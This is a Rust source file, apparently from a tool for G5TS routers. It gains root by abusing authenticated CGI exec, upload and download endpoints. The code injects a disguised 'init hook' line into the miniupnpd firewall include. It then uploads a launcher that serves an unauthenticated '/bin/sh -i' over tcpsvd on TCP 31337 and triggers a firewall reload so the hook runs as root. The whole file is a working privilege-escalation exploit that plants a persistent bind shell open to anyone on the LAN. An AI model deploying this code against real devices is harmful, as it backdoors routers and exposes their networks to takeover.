//! Root shell over LAN for G5TS firmware with firewall-include command support.
//!
//! The firewall include runs as root on every reload, so appending a transport
//! line to it and triggering a reload launches a `tcpsvd` that serves `/bin/sh`
//! on TCP 31337. From there commands run as root, one-shot or interactive.

use std::time::Duration;

use anyhow::{Context, Result, anyhow, bail};
use reqwest::header::CONTENT_TYPE;
use serde::Serialize;
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;
use tokio::time::{sleep, timeout};

use crate::g5ts::G5tsClient;
use crate::g5ts::commands::UbusCommand;

const COMMAND_SHELL_PORT: u16 = 31337;
const INCLUDE_PATH: &str = "/usr/share/miniupnpd/firewall.include";
const UPLOAD_PATH: &str = "/tmp/back_parameter";
const COMMAND_SCRIPT_PATH: &str = "/tmp/.init_hook.sh";
const CGI_EXEC_PATH: &str = "cgi-bin%2fcgi-exec";
const CGI_UPLOAD_PATH: &str = "cgi-bin%2fcgi-upload";
const CGI_DOWNLOAD_PATH: &str = "cgi-bin%2fcgi-download";

const OUTPUT_BEGIN: &str = "__CMD_OUTPUT_BEGIN__";
const OUTPUT_END: &str = "__CMD_OUTPUT_END__";
const COMMAND_TRANSPORT_MARKER: &str = "# init hook";

const COMMAND_TRANSPORT: &str = "# init hook\n\
[ -f /tmp/.init_hook.sh ] && sh /tmp/.init_hook.sh >> /tmp/.init_hook.log 2>&1\n\
# End init hook\n";

#[derive(Serialize)]
struct FirewallReloadCommand {
    #[serde(rename = "isTest")]
    is_test: u8,
    remote_web_access_enable: u8,
    wan_ping_enable: u8,
}

impl UbusCommand for FirewallReloadCommand {
    fn module(&self) -> &'static str {
        "zwrt_router.api"
    }

    fn method(&self) -> &'static str {
        "router_set_remote_acl"
    }
}

impl G5tsClient {
    /// Run a single command as root on the device and return its stdout.
    pub async fn shell(&self, command: &str) -> Result<String> {
        self.ensure_command_shell().await?;
        self.run_device_command(command).await
    }

    /// Connect to the root command shell, starting the transport if needed.
    ///
    /// The returned stream is a raw `/bin/sh -i` session; the caller bridges it
    /// to a terminal for interactive use.
    pub async fn shell_stream(&self) -> Result<TcpStream> {
        self.ensure_command_shell().await?;
        self.connect_command_shell(Duration::from_secs(5)).await
    }

    async fn connect_command_shell(&self, wait: Duration) -> Result<TcpStream> {
        let host = self.router_host()?;
        timeout(
            wait,
            TcpStream::connect((host.as_str(), COMMAND_SHELL_PORT)),
        )
        .await
        .context("Timed out connecting to the command shell")?
        .context("Failed to connect to the command shell")
    }

    async fn ensure_command_shell(&self) -> Result<()> {
        if self.command_shell_available().await {
            return Ok(());
        }

        let original = self
            .cgi_download(INCLUDE_PATH)
            .await
            .context("Failed to read the firewall include")?;
        let include = include_with_command_transport(&original)?;
        self.cgi_upload(&include)
            .await
            .context("Failed to upload the firewall include")?;
        for command in [
            format!("rm -f {INCLUDE_PATH}"),
            format!("cp {UPLOAD_PATH} {INCLUDE_PATH}"),
            format!("chmod 755 {INCLUDE_PATH}"),
        ] {
            self.cgi_exec(&command)
                .await
                .with_context(|| format!("Failed to run {command:?} as the CGI user"))?;
        }

        self.cgi_upload(
            format!(
                "tcpsvd -v 0.0.0.0 {COMMAND_SHELL_PORT} /bin/sh -i </dev/null >/dev/null 2>&1 &\nsleep 1\n"
            )
            .as_bytes(),
        )
        .await
        .context("Failed to upload the command shell launcher")?;
        for command in [
            format!("cp {UPLOAD_PATH} {COMMAND_SCRIPT_PATH}"),
            format!("chmod 755 {COMMAND_SCRIPT_PATH}"),
        ] {
            self.cgi_exec(&command)
                .await
                .with_context(|| format!("Failed to run {command:?} as the CGI user"))?;
        }

        timeout(
            Duration::from_secs(25),
            self.send(&FirewallReloadCommand {
                is_test: 1,
                remote_web_access_enable: 0,
                wan_ping_enable: 1,
            }),
        )
        .await
        .context("Timed out while triggering the firewall reload")?
        .context("Failed to trigger the firewall reload")?;

        for _ in 0..8 {
            sleep(Duration::from_millis(1500)).await;
            if self.command_shell_available().await {
                return Ok(());
            }
        }
        bail!(
            "Command shell did not start on TCP {COMMAND_SHELL_PORT}; this firmware may not support it"
        )
    }

    async fn cgi_exec(&self, command: &str) -> Result<String> {
        let body = serde_urlencoded::to_string([
            ("sessionid", self.token()),
            ("command", command.to_string()),
            ("stderr", "1".to_string()),
        ])?;
        let response = self
            .http(reqwest::Method::POST, CGI_EXEC_PATH)
            .header(CONTENT_TYPE, "application/x-www-form-urlencoded")
            .body(body)
            .send()
            .await?
            .error_for_status()?;
        Ok(response.text().await?)
    }

    async fn cgi_download(&self, path: &str) -> Result<Vec<u8>> {
        let body =
            serde_urlencoded::to_string([("sessionid", self.token()), ("path", path.to_string())])?;
        let response = self
            .http(reqwest::Method::POST, CGI_DOWNLOAD_PATH)
            .header(CONTENT_TYPE, "application/x-www-form-urlencoded")
            .body(body)
            .send()
            .await?
            .error_for_status()?;
        Ok(response.bytes().await?.to_vec())
    }

    async fn cgi_upload(&self, data: &[u8]) -> Result<()> {
        let boundary = format!(
            "----{:016x}{:016x}",
            rand::random::<u64>(),
            rand::random::<u64>()
        );
        let mut body = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"sessionid\"\r\n\r\n{}\r\n\
             --{boundary}\r\nContent-Disposition: form-data; name=\"filename\"\r\n\r\n{UPLOAD_PATH}\r\n\
             --{boundary}\r\nContent-Disposition: form-data; name=\"filedata\"; filename=\"f\"\r\nContent-Type: application/octet-stream\r\n\r\n",
            self.token()
        )
        .into_bytes();
        body.extend_from_slice(data);
        body.extend_from_slice(format!("\r\n--{boundary}--\r\n").as_bytes());

        self.http(reqwest::Method::POST, CGI_UPLOAD_PATH)
            .header(
                CONTENT_TYPE,
                format!("multipart/form-data; boundary={boundary}"),
            )
            .body(body)
            .send()
            .await?
            .error_for_status()?;
        Ok(())
    }

    fn router_host(&self) -> Result<String> {
        let target = reqwest::Url::parse(&self.target)?;
        target
            .host_str()
            .map(str::to_string)
            .ok_or_else(|| anyhow!("Router URL has no host"))
    }

    async fn command_shell_available(&self) -> bool {
        self.connect_command_shell(Duration::from_secs(3))
            .await
            .is_ok()
    }

    async fn run_device_command(&self, command: &str) -> Result<String> {
        let output = self
            .command_shell(&format!(
                "echo {OUTPUT_BEGIN}\n{command}\necho {OUTPUT_END}"
            ))
            .await?;
        let output = clean_command_output(&output);
        let lines: Vec<&str> = output.lines().collect();
        let begin = lines
            .iter()
            .position(|line| *line == OUTPUT_BEGIN)
            .ok_or_else(|| anyhow!("Command shell output is missing its start marker: {output}"))?;
        let end = lines
            .iter()
            .enumerate()
            .skip(begin + 1)
            .find_map(|(index, line)| (*line == OUTPUT_END).then_some(index))
            .ok_or_else(|| anyhow!("Command shell output is missing its end marker: {output}"))?;
        Ok(lines[begin + 1..end].join("\n"))
    }

    async fn command_shell(&self, command: &str) -> Result<String> {
        use tokio::io::AsyncReadExt;

        let mut stream = self.connect_command_shell(Duration::from_secs(5)).await?;
        timeout(
            Duration::from_secs(5),
            stream.write_all(format!("{command}\nexit\n").as_bytes()),
        )
        .await
        .context("Timed out writing to the command shell")?
        .context("Failed to write to the command shell")?;

        let mut output = Vec::new();
        timeout(Duration::from_secs(30), stream.read_to_end(&mut output))
            .await
            .context("Timed out waiting for the command shell")?
            .context("Failed to read from the command shell")?;
        Ok(String::from_utf8_lossy(&output).into_owned())
    }
}

fn include_with_command_transport(original: &[u8]) -> Result<Vec<u8>> {
    if original
        .windows(COMMAND_TRANSPORT_MARKER.len())
        .any(|window| window == COMMAND_TRANSPORT_MARKER.as_bytes())
    {
        return Ok(original.to_vec());
    }
    if !original.starts_with(b"#!/bin/sh") {
        bail!("Router returned an unexpected firewall include");
    }
    let first_line = original
        .iter()
        .position(|byte| *byte == b'\n')
        .ok_or_else(|| anyhow!("Router returned a truncated firewall include"))?;
    let mut include = Vec::with_capacity(original.len() + COMMAND_TRANSPORT.len());
    include.extend_from_slice(&original[..=first_line]);
    include.extend_from_slice(COMMAND_TRANSPORT.as_bytes());
    include.extend_from_slice(&original[first_line + 1..]);
    Ok(include)
}

fn clean_command_output(output: &str) -> String {
    let mut clean = String::with_capacity(output.len());
    for line in output.lines() {
        let mut line = line.trim_end_matches('\r');
        if line.contains("BusyBox v") {
            continue;
        }
        while let Some(rest) = line.strip_prefix("/ # ") {
            line = rest;
        }
        if line == "/ #" || line.trim().is_empty() {
            continue;
        }
        clean.push_str(line);
        clean.push('\n');
    }
    clean
}
